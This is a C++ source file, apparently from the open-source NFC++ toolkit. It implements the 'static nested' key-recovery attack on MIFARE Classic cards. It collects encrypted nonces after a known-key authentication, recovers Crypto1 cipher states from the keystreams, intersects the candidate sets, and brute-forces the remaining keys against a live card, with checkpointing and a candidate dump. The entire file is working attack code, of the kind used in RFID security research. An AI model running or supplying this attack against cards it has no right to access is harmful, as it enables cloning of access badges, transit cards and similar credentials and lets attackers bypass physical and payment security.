// SPDX-License-Identifier: GPL-3.0
/*
 * Copyright (C) 2026-present, RedbeanW.
 * This file is part of the NFC++ open source project.
 */

#include <algorithm>
#include <chrono>
#include <filesystem>
#include <format>
#include <fstream>
#include <future>
#include <span>
#include <string>
#include <thread>

#include <nfcpp/nfc.hpp>

#include "common/candidate_progress.h"
#include "common/static_nested.h"

#include "utility.h"

namespace nfcpp::static_nested {

using namespace mifare;

namespace {

auto collect_data(
    MifareClassicInitiator& mf_initiator,
    const ISO14443ACard&    card,
    std::uint8_t            block,
    MifareKey               key_type,
    std::uint64_t           key,
    std::uint8_t            target_block,
    MifareKey               target_key_type,
    bool                    force_detect_distance
) {
    MifareCrypto1Cipher           cipher;
    std::array<EncryptedNonce, 2> ret;

    auto& [nt_a, ks_a] = ret[0];
    auto& [nt_b, ks_b] = ret[1];

    std::uint32_t nt_1, nt_2, nt_3;

    mf_initiator.auth(cipher, key_type, card, block, key, false, nt_1);
    mf_initiator.auth(cipher, key_type, card, block, key, true, nt_2);
    mf_initiator.auth(cipher, key_type, card, block, key, true, nt_3);

    auto dist1 = nonce_distance(nt_1, nt_2);
    auto dist2 = nonce_distance(nt_1, nt_3);

    mf_initiator.select_card(card.uid);

    mf_initiator.auth(cipher, key_type, card, block, key, false, nt_1);

    // @see
    // https://github.com/RfidResearchGroup/proxmark3/blob/91263b69d36915926e9c4e4fc9d162c3c939fa74/armsrc/mifarecmd.c#L1656
    if (target_key_type == MifareKey::B && nt_1 == 0x009080A2
        && !force_detect_distance) {
        nt_a = prng_successor(nt_1, 161);
        nt_b = prng_successor(nt_1, 321);
    } else {
        nt_a = prng_successor(nt_1, dist1);
        nt_b = prng_successor(nt_1, dist2);
    }

    auto nt_enc2 =
        mf_initiator.encrypted_nonce(cipher, target_key_type, target_block);

    ks_a = nt_enc2 ^ nt_a;

    mf_initiator.select_card(card.uid);

    mf_initiator.auth(cipher, key_type, card, block, key, false, nt_1);
    mf_initiator.auth(cipher, key_type, card, block, key, true);

    auto nt_enc3 =
        mf_initiator.encrypted_nonce(cipher, target_key_type, target_block);

    ks_b = nt_enc3 ^ nt_b;

    // [Plus] Two samples with an identical keystream are one sample: the pool
    // cannot shrink below ~2^16 and the run burns hours. Warn loudly.
    if (ks_b == ks_a) {
        std::println(
            "[Plus] Warning: both samples share the keystream {:08X}; they are "
            "not independent, so the candidate pool will not shrink. Re-sample "
            "with another lever key or another sector.",
            ks_a
        );
    }

    return ret;
}

auto crypto1_get_16bits(const MifareCrypto1Cipher& state) {
    constexpr auto mask = 0x00ff0000;

    std::uint64_t high = state.even() & mask;
    std::uint64_t low  = state.odd() & mask;

    return (high << 32) | low;
}

auto recovery_sort(const EncryptedNonce& nt_enc, std::uint32_t nuid) {
    auto states =
        MifareCrypto1Cipher::recovery32(nt_enc.keystream, nt_enc.nonce ^ nuid);
    std::ranges::sort(*states, [](const auto& a, const auto& b) {
        return crypto1_get_16bits(a) > crypto1_get_16bits(b);
    });
    return states;
}

void rollback_paired_states(
    std::span<MifareCrypto1Cipher>& states_a,
    std::span<MifareCrypto1Cipher>& states_b,
    const EncryptedNonce&           nt_enc_a,
    const EncryptedNonce&           nt_enc_b,
    std::uint32_t                   nuid
) {
    auto read_a = states_a.begin();
    auto read_b = states_b.begin();

    auto inplace_a = states_a.begin();
    auto inplace_b = states_b.begin();

    auto eq_16b = [](const auto& a, const auto& b) {
        return crypto1_get_16bits(a) == crypto1_get_16bits(b);
    };
    auto ge_16b = [](const auto& a, const auto& b) {
        return crypto1_get_16bits(a) > crypto1_get_16bits(b);
    };
    auto le_16b = [](const auto& a, const auto& b) {
        return crypto1_get_16bits(a) < crypto1_get_16bits(b);
    };


    while (read_a < states_a.end() && read_b < states_b.end()) {
        if (eq_16b(*read_a, *read_b)) {
            auto cluster_first = *read_a;
            while (eq_16b(*read_a, cluster_first) && read_a < states_a.end()) {
                *inplace_a = *read_a;
                inplace_a->rollback_word(nt_enc_a.nonce ^ nuid, false);
                inplace_a++;
                read_a++;
            }
            cluster_first = *read_b;
            while (eq_16b(*read_b, cluster_first) && read_b < states_b.end()) {
                *inplace_b = *read_b;
                inplace_b->rollback_word(nt_enc_b.nonce ^ nuid, false);
                inplace_b++;
                read_b++;
            }
        } else {
            while (read_a < states_a.end() && ge_16b(*read_a, *read_b))
                read_a++;
            while (read_b < states_b.end() && le_16b(*read_a, *read_b))
                read_b++;
        }
    }

    states_a = states_a.first(inplace_a - states_a.begin());
    states_b = states_b.first(inplace_b - states_b.begin());
}

auto find_intersection(
    std::span<MifareCrypto1Cipher> states_a,
    std::span<MifareCrypto1Cipher> states_b
) {
    auto proj = [](const auto& state) {
        return (static_cast<std::uint64_t>(state.even()) << 32) | state.odd();
    };
    std::ranges::sort(states_a, {}, proj);
    std::ranges::sort(states_b, {}, proj);

    std::vector<MifareCrypto1Cipher> ret;
    std::ranges::set_intersection(
        states_a,
        states_b,
        std::back_inserter(ret),
        {},
        proj,
        proj
    );

    return ret;
}

// [Plus] Number of verified candidates between two progress file updates.
constexpr std::size_t progress_save_interval =
    candidate_progress::save_interval;

std::optional<std::uint64_t> test_candidate_keys_worker(
    std::stop_token                      token,
    std::atomic<std::size_t>&            progress,
    MifareClassicInitiator&              mf_initiator,
    const ISO14443ACard&                 card,
    std::uint8_t                         target_block,
    MifareKey                            target_key_type,
    std::span<const MifareCrypto1Cipher> candidates,
    std::size_t                          base,
    std::string                          progress_file
) {
    MifareCrypto1Cipher cipher;
    for (auto candidate : candidates) {
        if (token.stop_requested()) break;

        auto key = candidate.get_lfsr();
        if (mf_initiator
                .test_key(cipher, target_key_type, card, target_block, key)) {
            return key;
        }

        auto verified = progress.fetch_add(1, std::memory_order_relaxed) + 1;

        // [Plus] Save the checkpoint; `base` keeps the position global.
        if (!progress_file.empty()
            && verified % progress_save_interval == 0) {
            candidate_progress::save(progress_file, base + verified);
        }
    }
    return std::nullopt;
}

void test_candidate_keys_reporter(
    std::stop_token           token,
    std::atomic<std::size_t>& progress,
    std::size_t               begin,
    std::size_t               total_candidates
) {
    using namespace std::chrono;

    auto start_time = steady_clock::now();

    while (!token.stop_requested()) {
        auto current_progress = progress.load(std::memory_order_relaxed);

        // [Plus] `current_position` is global, `current_progress` is local to
        // the tested range.
        auto current_position = begin + current_progress;

        auto current_time = steady_clock::now();
        auto past_time    = duration_cast<seconds>(current_time - start_time);
        auto reader_speed = past_time.count() > 0
                          ? static_cast<double>(current_progress)
                                / static_cast<double>(past_time.count())
                          : 0.0;

        auto remaining = total_candidates > current_position
                       ? total_candidates - current_position
                       : 0uz;
        auto estimated_time_s = reader_speed > 0.0
            ? util::format_duration(seconds(static_cast<std::uint64_t>(
                  static_cast<double>(remaining) / reader_speed
              )))
            : std::string("unknown");

        std::print(
            "\r\r\033[2KTesting keys... ({}/{}){} {:.2f} keys/s, estimated time: "
            "{}. (worst-case scenario)",
            current_position,
            total_candidates,
            begin > 0 ? std::format("  [已跳过 {}]", begin) : std::string{},
            reader_speed,
            estimated_time_s
        );
        std::fflush(stdout);

        std::this_thread::sleep_for(50ms);
    }
}

} // namespace

StaticNestedResult execute(
    MifareClassicInitiator& mf_initiator,
    const ISO14443ACard&    card,
    std::uint8_t            block,
    MifareKey               key_type,
    std::uint64_t           key,
    std::uint8_t            target_block,
    MifareKey               target_key_type,
    bool                    force_detect_distance,
    CandidateRange          range
) {
    using namespace std::chrono;

    if (!mf_initiator.select_card(card.uid)) {
        throw std::runtime_error("Tag moved out.");
    }

    auto nt_encs = collect_data(
        mf_initiator,
        card,
        block,
        key_type,
        key,
        target_block,
        target_key_type,
        force_detect_distance
    );

    // TODO: Libc++ does not yet support C++23 std::views::enumerate
    for (auto i : std::views::iota(0uz, nt_encs.size())) {
        std::println(
            "NtEnc_{0} = {1:08X} KeyStream_{0} = {2:08X}",
            i,
            nt_encs[i].nonce,
            nt_encs[i].keystream
        );
    }

    auto future_states_a =
        std::async(std::launch::async, recovery_sort, nt_encs[0], card.nuid);
    auto future_states_b =
        std::async(std::launch::async, recovery_sort, nt_encs[1], card.nuid);
    auto recovered_states_a = future_states_a.get();
    auto recovered_states_b = future_states_b.get();

    auto rolled_back_states_a = *recovered_states_a;
    auto rolled_back_states_b = *recovered_states_b;
    rollback_paired_states(
        rolled_back_states_a,
        rolled_back_states_b,
        nt_encs[0],
        nt_encs[1],
        card.nuid
    );

    auto candidate_states =
        find_intersection(rolled_back_states_a, rolled_back_states_b);
    const auto total_candidates = candidate_states.size();

    // [Plus] Clamp the requested range onto the recovered candidate pool.
    auto begin = std::min(range.begin, total_candidates);
    auto end   = std::min(range.end, total_candidates);
    if (end < begin) {
        end = begin;
    }

    std::println("Found {} candidate keys.", total_candidates);

    // [Plus] Optional dump of the whole candidate pool for offline intersection.
    if (!range.dump_candidates.empty()) {
        if (std::ofstream ofs(range.dump_candidates, std::ios::trunc); ofs) {
            for (const auto& st : candidate_states) {
                std::println(ofs, "{:012X}", static_cast<unsigned long long>(st.get_lfsr()));
            }
            std::println("[Plus] Candidates written to {}.", range.dump_candidates);
        } else {
            std::println("[Plus] Cannot write candidates to {}.", range.dump_candidates);
        }
    }
    if (begin != 0 || end != total_candidates) {
        std::println(
            "[Plus] Testing candidates [{}, {}] out of {} ({} keys).",
            begin + 1,
            end,
            total_candidates,
            end - begin
        );
    }
    if (!range.progress_file.empty()) {
        std::println(
            "[Plus] Progress file: {} (saved every {} tested keys).",
            range.progress_file,
            progress_save_interval
        );
    }

    std::span<const MifareCrypto1Cipher> candidates =
        std::span<const MifareCrypto1Cipher>(candidate_states)
            .subspan(begin, end - begin);

    std::atomic<std::size_t> progress{};

    std::packaged_task worker_task(test_candidate_keys_worker);
    auto               worker_future = worker_task.get_future();

    auto start_time = steady_clock::now();

    std::jthread worker(
        std::move(worker_task),
        std::ref(progress),
        std::ref(mf_initiator),
        std::cref(card),
        target_block,
        target_key_type,
        candidates,
        begin,
        range.progress_file
    );

    std::jthread reporter(
        test_candidate_keys_reporter,
        std::ref(progress),
        begin,
        end
    );

    while (true) {
        if (worker_future.wait_for(0s) == std::future_status::ready) {
            reporter.request_stop();
            break;
        }
        std::this_thread::sleep_for(100ms);
    }

    auto end_time = steady_clock::now();

    auto attack_result = worker_future.get();

    // [Plus] The progress file is only meaningful while work remains: remove it
    // when the key has been found or when the whole range has been verified.
    if (!range.progress_file.empty()) {
        const auto verified = progress.load(std::memory_order_relaxed);
        if (attack_result.has_value() || begin + verified >= end) {
            candidate_progress::remove(range.progress_file);
        } else {
            std::println(
                "\r\033[2K[Plus] Progress saved: next candidate {}, file {}.",
                begin + verified + 1,
                range.progress_file
            );
        }
    }

    return {
        attack_result.has_value(),
        attack_result ? *attack_result : 0,
        duration_cast<seconds>(end_time - start_time),
        progress + 1
    };
}

} // namespace nfcpp::static_nested